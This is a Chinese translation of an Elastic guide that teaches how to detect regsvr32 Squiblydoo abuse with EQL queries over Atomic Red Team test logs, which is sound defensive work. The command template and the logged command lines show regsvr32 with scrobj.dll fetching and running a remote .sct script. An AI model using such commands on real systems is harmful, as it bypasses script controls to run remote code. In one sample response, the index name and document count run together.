# 示例：使用 EQL 检测威胁（Example: Detect threats with EQL）

本示例教程展示如何使用 EQL 检测安全威胁和其他可疑行为。假设任务是检测 Windows 事件日志中的 `regsvr32` 滥用。

`regsvr32.exe` 是 Windows 中用于注册 `.dll` 库的内置命令行工具。作为原生工具，`regsvr32.exe` 具有受信状态，可绕过大多数白名单软件和脚本拦截器。攻击者若能访问用户的命令行，就可以通过 `.dll` 库使用 `regsvr32.exe` 运行恶意脚本，即使在不允许此类脚本的机器上也是如此。

regsvr32 滥用的一种常见变体是 Squiblydoo 攻击。在这种攻击中，`regsvr32.exe` 命令使用 `scrobj.dll` 库注册并运行远程脚本，形如：

```text
"regsvr32.exe  /s /u /i:<script-url> scrobj.dll"
```

## 准备

本教程使用来自 Atomic Red Team 的测试数据集，其中包含模拟 Squiblydoo 攻击的事件，且数据已映射到 Elastic Common Schema（ECS）字段。

### 1. 创建启用 data stream 的索引模板

```bash
PUT /_index_template/my-data-stream-template
{
  "index_patterns": ["my-data-stream*"],
  "data_stream": {},
  "priority": 500
}
```

### 2. 下载示例数据

下载 `normalized-T1117-AtomicRed-regsvr32.json`：

```text
https://raw.githubusercontent.com/elastic/elasticsearch/8.18/docs/src/yamlRestTest/resources/normalized-T1117-AtomicRed-regsvr32.json
```

### 3. 使用 bulk API 将数据索引到匹配的流

```bash
curl -H "Content-Type: application/json" -XPOST "localhost:9200/my-data-stream/_bulk?pretty&refresh" --data-binary "@normalized-T1117-AtomicRed-regsvr32.json"
```

### 4. 使用 cat indices API 验证数据已索引

```bash
GET /_cat/indices/my-data-stream?v=true&h=health,status,index,docs.count
```

响应：

```text
health status index                                 docs.count
yellow open   .ds-my-data-stream-2099.12.07-000001150
```

响应中 `docs.count` 应为 `150`。

## 获取 regsvr32 事件计数

首先获取与 `regsvr32.exe` 进程关联的事件数：

```bash
GET /my-data-stream/_eql/search?filter_path=-hits.events
{
  "query": """
    any where process.name == "regsvr32.exe"
  """,
  "size": 200
}
```

- `?filter_path=-hits.events` 从响应中排除 `hits.events` 属性，因为此搜索只用于获取事件计数，不需要匹配事件列表。
- `any where process.name == "regsvr32.exe"` 匹配任何 `process.name` 为 `regsvr32.exe` 的事件。
- `size: 200` 最多返回 200 个匹配命中。

响应返回 143 个相关事件：

```json
{
  "is_partial": false,
  "is_running": false,
  "took": 60,
  "timed_out": false,
  "hits": {
    "total": {
      "value": 143,
      "relation": "eq"
    }
  }
}
```

## 检查命令行痕迹

`regsvr32.exe` 进程关联了 143 个事件，但 `regsvr32.exe` 最初是如何被调用的？是谁调用的？`regsvr32.exe` 是命令行工具，可将结果缩小到使用了命令行的进程：

```bash
GET /my-data-stream/_eql/search
{
  "query": """
    process where process.name == "regsvr32.exe" and process.command_line.keyword != null
  """
}
```

该查询匹配一个 `event.type` 为 `creation` 的事件，表明 `regsvr32.exe` 进程启动。根据事件的 `process.command_line` 值，`regsvr32.exe` 使用 `scrobj.dll` 注册了脚本 `RegSvr32.sct`，符合 Squiblydoo 攻击行为。

响应：

```json
{
  ...
  "hits": {
    "total": {
      "value": 1,
      "relation": "eq"
    },
    "events": [
      {
        "_index": ".ds-my-data-stream-2099.12.07-000001",
        "_id": "gl5MJXMBMk1dGnErnBW8",
        "_source": {
          "process": {
            "parent": {
              "name": "cmd.exe",
              "entity_id": "{42FC7E13-CBCB-5C05-0000-0010AA385401}",
              "executable": "C:\\Windows\\System32\\cmd.exe"
            },
            "name": "regsvr32.exe",
            "pid": 2012,
            "entity_id": "{42FC7E13-CBCB-5C05-0000-0010A0395401}",
            "command_line": "regsvr32.exe  /s /u /i:https://raw.githubusercontent.com/redcanaryco/atomic-red-team/master/atomics/T1117/RegSvr32.sct scrobj.dll",
            "executable": "C:\\Windows\\System32\\regsvr32.exe",
            "ppid": 2652
          },
          "logon_id": 217055,
          "@timestamp": 131883573237130000,
          "event": {
            "category": "process",
            "type": "creation"
          },
          "user": {
            "full_name": "bob",
            "domain": "ART-DESKTOP",
            "id": "ART-DESKTOP\\bob"
          }
        }
      }
    ]
  }
}
```

## 检查恶意脚本加载

检查 `regsvr32.exe` 之后是否加载了 `scrobj.dll` 库：

```bash
GET /my-data-stream/_eql/search
{
  "query": """
    library where process.name == "regsvr32.exe" and dll.name == "scrobj.dll"
  """
}
```

该查询匹配一个事件，确认 `scrobj.dll` 已被加载。

响应：

```json
{
  ...
  "hits": {
    "total": {
      "value": 1,
      "relation": "eq"
    },
    "events": [
      {
        "_index": ".ds-my-data-stream-2099.12.07-000001",
        "_id": "ol5MJXMBMk1dGnErnBW8",
        "_source": {
          "process": {
            "name": "regsvr32.exe",
            "pid": 2012,
            "entity_id": "{42FC7E13-CBCB-5C05-0000-0010A0395401}",
            "executable": "C:\\Windows\\System32\\regsvr32.exe"
          },
          "@timestamp": 131883573237450016,
          "dll": {
            "path": "C:\\Windows\\System32\\scrobj.dll",
            "name": "scrobj.dll"
          },
          "event": {
            "category": "library"
          }
        }
      }
    ]
  }
}
```

## 判断攻击成功的可能性

许多情况下，攻击者使用恶意脚本连接远程服务器或下载其他文件。可使用 EQL sequence 查询检查以下事件序列：

1. 一个 `regsvr32.exe` 进程
2. 同一进程加载 `scrobj.dll` 库
3. 同一进程的任何网络事件

根据上一个响应中的命令行值，预期能找到匹配。但此查询并非针对该特定命令，而是寻找足够通用、可检测类似威胁的可疑行为模式。

```bash
GET /my-data-stream/_eql/search
{
  "query": """
    sequence by process.pid
      [process where process.name == "regsvr32.exe"]
      [library where dll.name == "scrobj.dll"]
      [network where true]
  """
}
```

该查询匹配一个序列，表明攻击很可能成功。

响应：

```json
{
  ...
  "hits": {
    "total": {
      "value": 1,
      "relation": "eq"
    },
    "sequences": [
      {
        "join_keys": [
          2012
        ],
        "events": [
          {
            "_index": ".ds-my-data-stream-2099.12.07-000001",
            "_id": "gl5MJXMBMk1dGnErnBW8",
            "_source": {
              "process": {
                "parent": {
                  "name": "cmd.exe",
                  "entity_id": "{42FC7E13-CBCB-5C05-0000-0010AA385401}",
                  "executable": "C:\\Windows\\System32\\cmd.exe"
                },
                "name": "regsvr32.exe",
                "pid": 2012,
                "entity_id": "{42FC7E13-CBCB-5C05-0000-0010A0395401}",
                "command_line": "regsvr32.exe  /s /u /i:https://raw.githubusercontent.com/redcanaryco/atomic-red-team/master/atomics/T1117/RegSvr32.sct scrobj.dll",
                "executable": "C:\\Windows\\System32\\regsvr32.exe",
                "ppid": 2652
              },
              "logon_id": 217055,
              "@timestamp": 131883573237130000,
              "event": {
                "category": "process",
                "type": "creation"
              },
              "user": {
                "full_name": "bob",
                "domain": "ART-DESKTOP",
                "id": "ART-DESKTOP\\bob"
              }
            }
          },
          {
            "_index": ".ds-my-data-stream-2099.12.07-000001",
            "_id": "ol5MJXMBMk1dGnErnBW8",
            "_source": {
              "process": {
                "name": "regsvr32.exe",
                "pid": 2012,
                "entity_id": "{42FC7E13-CBCB-5C05-0000-0010A0395401}",
                "executable": "C:\\Windows\\System32\\regsvr32.exe"
              },
              "@timestamp": 131883573237450016,
              "dll": {
                "path": "C:\\Windows\\System32\\scrobj.dll",
                "name": "scrobj.dll"
              },
              "event": {
                "category": "library"
              }
            }
          },
          {
            "_index": ".ds-my-data-stream-2099.12.07-000001",
            "_id": "EF5MJXMBMk1dGnErBa9",
            "_source": {
              "process": {
                "name": "regsvr32.exe",
                "pid": 2012,
                "entity_id": "{42FC7E13-CBCB-5C05-0000-0010A0395401}",
                "executable": "C:\\Windows\\System32\\regsvr32.exe"
              },
              "@timestamp": 131883573238680000,
              "destination": {
                "address": "151.101.48.133",
                "port": "443"
              },
              "source": {
                "address": "192.168.162.134",
                "port": "50505"
              },
              "event": {
                "category": "network"
              },
              "user": {
                "full_name": "bob",
                "domain": "ART-DESKTOP",
                "id": "ART-DESKTOP\\bob"
              },
              "network": {
                "protocol": "tcp",
                "direction": "outbound"
              }
            }
          }
        ]
      }
    ]
  }
}
```

> [原文链接](https://www.elastic.co/guide/en/elasticsearch/reference/8.18/eql-ex-threat-detection.html)
